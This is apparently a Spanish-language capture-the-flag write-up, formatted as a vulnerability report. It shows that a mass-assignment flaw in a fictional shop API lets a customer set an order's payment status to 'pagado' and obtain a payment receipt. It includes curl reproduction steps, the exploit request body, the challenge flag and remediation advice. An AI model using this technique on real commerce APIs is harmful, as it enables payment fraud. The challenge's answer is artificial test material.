# Cobro sin recaudo: Cobre Comercio

**Flag:** VDP{r3c4ud0_p4g0_n0t4}

**Resumen**

`PATCH /v1/pedidos/{pedido}` (`editarPedido`), la ruta con la que el cliente corrige los datos de entrega, acepta y aplica el campo `estado_pago` aunque el contrato `DatosDeEntrega` (additionalProperties: false) solo permite `direccion_entrega`, `telefono_contacto` y `notas_entrega`. La cuenta de cliente Carolina Restrepo envió `PATCH /v1/pedidos/CC-2026-0451` con `{"estado_pago":"pagado"}` sobre un pedido que estaba `pendiente`, sin referencia de pago y sin confirmación de la pasarela. La API respondió `200`: el pedido pasó a `estado_pago: "pagado"` y `comprobante_disponible: true`, y la bitácora registró el movimiento `estado_pago_actualizado` con `autoriza: "cliente"`. Al consultar `GET /v1/pedidos/CC-2026-0451/comprobante` se obtuvo el comprobante `CC-RECAUDO-0451` con `confirmado_por: null`, `referencia_pago: null` y la nota de auditoría que contiene la marca `VDP{r3c4ud0_p4g0_n0t4}`.

**Pasos para reproducir**

Base: `https://851e21300674.vpd.do`.

1. Iniciar sesión con la cuenta de cliente publicada:

   ```
   curl -sS -X POST 'https://851e21300674.vpd.do/v1/sesion' \
     -H 'Content-Type: application/json' \
     -d '{"correo":"carolina.restrepo@correo.test","clave":"CobreComercio2026"}'
   ```

   Devuelve un token de rol `cliente` (cuenta `US-101`, Carolina Restrepo) que se envía en `Authorization: Bearer <token>`. `GET /v1/pedidos` lista `CC-2026-0451` con `estado_pago: "pendiente"`, `estado_pedido: "creado"` y `referencia_pago: null`.

2. Estado previo del comprobante: `GET /v1/pedidos/CC-2026-0451/comprobante` responde `409`:

   ```json
   {"error":{"codigo":"pago_no_confirmado","mensaje":"El comprobante solo existe cuando la pasarela confirmó el pago del pedido."}}
   ```

3. Enviar el campo de pago en el cuerpo de la edición de entrega:

   ```
   curl -sS -X PATCH 'https://851e21300674.vpd.do/v1/pedidos/CC-2026-0451' \
     -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
     -d '{"estado_pago":"pagado"}'
   ```

   Respuesta `200` (extracto):

   ```json
   {"pedido":{"codigo":"CC-2026-0451","total":187900,"estado_pago":"pagado",
     "estado_pedido":"creado","direccion_entrega":"Calle 38 Sur # 72-14, apartamento 302, Kennedy",
     "referencia_pago":null,"comprobante_disponible":true},
    "movimientos":[{"fecha":"2026-12-20T13:37:17-05:00","tipo":"estado_pago_actualizado",
      "descripcion":"El estado del pago del pedido se actualizó desde la edición del pedido.",
      "autoriza":"cliente","usuario":"Carolina Restrepo"}]}
   ```

   `GET /v1/pedidos/CC-2026-0451` confirma `estado_pago: "pagado"`, `referencia_pago: null` y `comprobante_disponible: true`; `GET /v1/pedidos/CC-2026-0451/bitacora` confirma que el único movimiento nuevo es `estado_pago_actualizado`, `autoriza: "cliente"`, con el texto «El estado del pago del pedido se actualizó desde la edición del pedido.». No hay `pago_iniciado` por la pasarela ni `pago_confirmado`.

4. Consultar el comprobante de recaudo: `GET /v1/pedidos/CC-2026-0451/comprobante` devuelve `200`:

   ```json
   {"codigo":"CC-2026-0451","sello":"CC-RECAUDO-0451","estado_pago":"pagado",
    "fecha":"2026-12-20T13:37:17-05:00","confirmado_por":null,"referencia_pago":null,
    "nota_auditoria":"Nota de auditoría de recaudo: VDP{r3c4ud0_p4g0_n0t4}. Radicado interno del área de recaudo de Cobre Comercio; acompaña únicamente al comprobante del pedido señalado."}
   ```

   La marca `VDP{r3c4ud0_p4g0_n0t4}` aparece en `nota_auditoria` de este comprobante, que antes de la edición no existía (409).

5. Control negativo y precisión de la causa: en el pedido `CC-2026-0433` (con `referencia_pago: PAG-2026-9021`, `en_proceso`), un `PATCH` con un campo realmente fuera del contrato devuelve `400` con código `campo_desconocido` («El campo «campo_raro» no hace parte del contrato.»). En cambio, un `PATCH` con `{"direccion_entrega":"Carrera 79 # 38-52 sur, Belén","estado_pago":"pagado"}` responde `200`, actualiza la dirección y pasa `estado_pago` de `en_proceso` a `pagado`, con dos movimientos en la bitácora: `entrega_actualizada` y `estado_pago_actualizado`, ambos `autoriza: "cliente"`. Es decir, la ruta distingue campos desconocidos en general, pero no excluye `estado_pago` (un campo del servidor) de los datos que un cliente puede actualizar.

**Causa raíz**

La petición `PATCH /v1/pedidos/{pedido}` se procesa con una actualización de campos demasiado permisiva (mass assignment / over-posting): el contrato define `DatosDeEntrega` con `additionalProperties: false` y solo tres campos de entrega, pero la implementación acepta también `estado_pago` y lo escribe en el pedido, atribuyendo el movimiento a `autoriza: "cliente"`. El estado del pago es un campo del servidor que solo debe cambiar la pasarela (o el equipo de recaudo) al confirmar una referencia (`POST /v1/pagos/{referencia}/confirmacion`), como dicen la descripción general y la política del pago. Al no aplicar una lista blanca estricta ni separar la actualización de entrega de los campos del ciclo de pago, el cliente puede fijar `estado_pago: "pagado"` en un pedido pendiente o en proceso sin que exista una referencia confirmada (`referencia_pago` puede ser `null` o quedar `PAG-…`), y el servidor habilita `comprobante_disponible`, emite el comprobante y deja una bitácora que contradice la política («autoriza: cliente» en `estado_pago_actualizado`).

**Impacto**

Cualquier cliente puede marcar como pagados sus propios pedidos sin pagar y sin que la pasarela confirme ninguna referencia: en la prueba, `CC-2026-0451` pasó de `pendiente` a `pagado` (`referencia_pago: null`, `confirmado_por: null`) y se emitió el comprobante de recaudo `CC-RECAUDO-0451`. Como el estado `pagado` es lo que habilita el comprobante y el despacho de la mercancía por parte del comercio, el fallo permite obtener comprobantes falsos de recaudo y que se despache un pedido que nadie pagó. Rompe la única regla del negocio («el estado del pago solo cambia cuando la pasarela confirma»), afecta el recaudo y la contabilidad de los comercios y de Cobre Comercio, y deja la bitácora de auditoría registrando como autorizado por el cliente un cambio de estado que debió venir de la pasarela; el alcance es la cuenta del cliente publicada sobre sus propios pedidos, sin necesidad de cuentas de comercio ni de la pasarela.

**Remediación sugerida**

1. Aplicar una lista blanca estricta en `PATCH /v1/pedidos/{pedido}`: aceptar solo `direccion_entrega`, `telefono_contacto` y `notas_entrega` (los campos de `DatosDeEntrega`) y rechazar cualquier otra clave con `400 campo_desconocido` antes de mutar el pedido. No usar un `dict` genérico del cuerpo para asignar atributos del modelo: construir explícitamente el objeto de actualización de entrega y nunca incluir `estado_pago`, `estado_pedido`, `total`, `items`, `referencia_pago`, `comprobante_disponible`, `comercio`, `cliente` ni `codigo`. Aplicar la misma validación estricta a `POST /v1/pedidos` y a cualquier otra ruta de escritura.
2. Dejar la transición de `estado_pago` exclusivamente en los servicios de pago autorizados: `POST /v1/pedidos/{pedido}/pagos` solo inicia la referencia (`en_proceso`) y `POST /v1/pagos/{referencia}/confirmacion` la confirma/rechaza con rol `pasarela` o `operador` e `Idempotency-Key`; comprobar en servidor el rol y el estado anterior antes de cada transición. El cliente no tiene ninguna ruta que fije el estado del pago.
3. Añadir una invariante/validación de transiciones y auditoría: ningún cambio de `estado_pago` puede quedar con `autoriza: "cliente"`; solo la pasarela (o el rol autorizado) puede generar `pago_confirmado`/`pago_rechazado` y el comprobante debe exigir un pago confirmado real (`confirmado_por` y `referencia_pago` válidos), no solo el campo `estado_pago`.
4. Pruebas de regresión: (a) `PATCH` con `estado_pago`, `estado_pedido`, `total`, `items`, `referencia_pago` o `comprobante_disponible` en un pedido pendiente/en proceso → `400 campo_desconocido` y sin cambio; (b) `PATCH` solo con campos de entrega actualiza el pedido y deja `estado_pago` intacto; (c) `GET /comprobante` sigue respondiendo `409 pago_no_confirmado` para un pedido no confirmado por la pasarela; (d) `POST /v1/pedidos/{id}/pagos` y `POST /v1/pagos/{ref}/confirmacion` con el rol correcto siguen funcionando y la bitácora muestra `autoriza: pasarela`; (e) `despachar` responde `409` si no hay pago confirmado.

**Referencias**

- VDP.DO, CTF Noche Bug-ena, reto 9, «Cobro sin recaudo: Cobre Comercio»; `openapi.yaml` (`DatosDeEntrega` adicionalProperties: false; descripción de Roles, Pagos y `editarPedido`), `coleccion-cobrecomercio.postman.json`.
- Evidencia: `POST /v1/sesion` (rol cliente), `GET /v1/pedidos` (`CC-2026-0451` pendiente, `CC-2026-0433` en proceso), `GET /v1/pedidos/CC-2026-0451/comprobante` antes `409 pago_no_confirmado`, `PATCH /v1/pedidos/CC-2026-0451` con `{"estado_pago":"pagado"}` → `200` y `estado_pago: pagado`, `comprobante_disponible: true`; bitácora con `estado_pago_actualizado` / `autoriza: cliente`; `GET /v1/pedidos/CC-2026-0451/comprobante` → `CC-RECAUDO-0451`, `confirmado_por: null`, `referencia_pago: null`, `nota_auditoria` con `VDP{r3c4ud0_p4g0_n0t4}`; control negativo `campo_raro` → `400 campo_desconocido`.
- OWASP API Security Top 10 2023 API3:2023 – Broken Object Property Level Authorization (Mass Assignment): https://owasp.org/API-Security/editions/2023/en/0xa3-broken-object-property-level-authorization/ · CWE-915: https://cwe.mitre.org/data/definitions/915.html
